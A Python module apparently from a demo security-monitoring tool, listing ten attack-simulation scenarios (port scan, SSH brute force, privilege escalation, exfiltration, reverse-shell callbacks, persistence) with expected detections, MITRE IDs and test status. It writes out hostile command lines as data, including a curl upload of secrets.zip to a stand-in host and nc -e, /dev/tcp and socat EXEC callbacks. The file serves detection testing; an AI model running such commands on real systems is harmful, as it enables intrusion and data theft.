"""Deterministic validation matrix scenarios for MiniSOC demos.

These records are planning/demo content only. They describe what an analyst
should run and capture; they do not claim that any live detection just fired.
"""

from __future__ import annotations

from collections import Counter


VALIDATION_SCENARIOS = [
    {
        "name": "Nmap port scan",
        "simulation": "nmap -sS -Pn -p 1-1000 10.10.1.10 from a Kali test host.",
        "expected": "PORT_SCAN correlation with source IP, destination host, and scanned port count.",
        "mitre": "T1046 Network Service Discovery",
        "status": "PASS",
        "evidence": "Scanner IP, destination IP, sampled scanned ports, incident row, timeline entries.",
        "notes": "Use the lab scanner host or a documented attacker source.",
    },
    {
        "name": "SSH brute force",
        "simulation": "Hydra or repeated ssh password failures against admin over a short window.",
        "expected": "SSH_BRUTE_FORCE alert with failed attempt count and target user.",
        "mitre": "T1110 Brute Force",
        "status": "PASS",
        "evidence": "Attacker IP, target user, failed count, raw auth.log samples, incident detail.",
        "notes": "Keep credentials synthetic and scoped to the lab.",
    },
    {
        "name": "Successful login + privilege escalation",
        "simulation": "SSH login as finance.ops followed by sudo /bin/bash or sudo usermod activity.",
        "expected": "PRIVILEGE_ESCALATION or HOST_COMPROMISE_CRITICAL correlation after login context.",
        "mitre": "T1548 Abuse Elevation Control Mechanism",
        "status": "PASS",
        "evidence": "Successful login event, elevated command, user, source IP, MITRE section.",
        "notes": "Validate the timeline links login and sudo activity clearly.",
    },
    {
        "name": "Lateral movement over SSH/SCP",
        "simulation": "Use a compromised account to ssh or scp from one internal host to another.",
        "expected": "LATERAL_MOVEMENT_SSH alert with remote target context.",
        "mitre": "T1021.004 SSH",
        "status": "REVIEW",
        "evidence": "Source host, destination host, user, SSH/SCP command, related case context.",
        "notes": "Review when only command telemetry is available without destination auth logs.",
    },
    {
        "name": "Data exfiltration attempt",
        "simulation": "curl -T secrets.zip https://files.example.net/upload or repeated scp outbound.",
        "expected": "DATA_EXFILTRATION_ATTEMPT or POSSIBLE_DATA_EXFILTRATION signal.",
        "mitre": "T1041 Exfiltration Over C2 Channel",
        "status": "REVIEW",
        "evidence": "Command string, remote destination, file path, user, incident timeline.",
        "notes": "Planning scenario; do not treat as proof transfer completed.",
    },
    {
        "name": "Confirmed exfiltration after compromise",
        "simulation": "Compromised account performs outbound scp after brute force and privilege escalation.",
        "expected": "DATA_EXFILTRATION_CONFIRMED or multi-stage compromise correlation.",
        "mitre": "T1041 Exfiltration Over C2 Channel",
        "status": "PASS",
        "evidence": "Prior compromise case, transfer command, destination, disposition, escalation notes.",
        "notes": "Use deterministic demo artifacts rather than sensitive files.",
    },
    {
        "name": "Internal scanner false positive",
        "simulation": "Approved scanner performs routine TCP probes from 10.10.50.10.",
        "expected": "PORT_SCAN signal resolved or suppressed as authorized scanner activity.",
        "mitre": "T1046 Network Service Discovery",
        "status": "PASS",
        "evidence": "Scanner inventory record, suppression rule, suppressed alert row, audit entry.",
        "notes": "Demonstrates tuning workflow, not missed detection.",
    },
    {
        "name": "Suspicious outbound callback",
        "simulation": "bash /dev/tcp, nc -e, socat EXEC, or curl payload command in command logs.",
        "expected": "SUSPICIOUS_OUTBOUND_CALLBACK alert with callback host and command.",
        "mitre": "T1095 Non-Application Layer Protocol",
        "status": "PASS",
        "evidence": "User, command, callback host/port, host context, incident detail timeline.",
        "notes": "Prefer inert lab callback targets for screenshots.",
    },
    {
        "name": "Persistence via authorized_keys",
        "simulation": "Append an unexpected SSH public key to ~/.ssh/authorized_keys.",
        "expected": "PERSISTENCE_AUTHORIZED_KEYS alert with command evidence.",
        "mitre": "T1098.004 SSH Authorized Keys",
        "status": "NOT TESTED",
        "evidence": "Modified file path, command line, user, host, key fingerprint.",
        "notes": "Needs safe lab filesystem setup before execution.",
    },
    {
        "name": "Cron persistence",
        "simulation": "Add */5 * * * * /tmp/.cache/agent to a user crontab in the lab.",
        "expected": "PERSISTENCE_CRON alert with scheduled command evidence.",
        "mitre": "T1053.003 Cron",
        "status": "NOT TESTED",
        "evidence": "Crontab line, user, host, command path, incident row.",
        "notes": "Use a harmless placeholder command and remove it after validation.",
    },
]


def validation_matrix_summary(scenarios=None):
    scenarios = scenarios or VALIDATION_SCENARIOS
    counts = Counter(scenario["status"] for scenario in scenarios)
    return {
        "total": len(scenarios),
        "passed": counts["PASS"],
        "review": counts["REVIEW"],
        "not_tested": counts["NOT TESTED"],
    }


def validation_matrix_scenarios():
    return [scenario.copy() for scenario in VALIDATION_SCENARIOS]
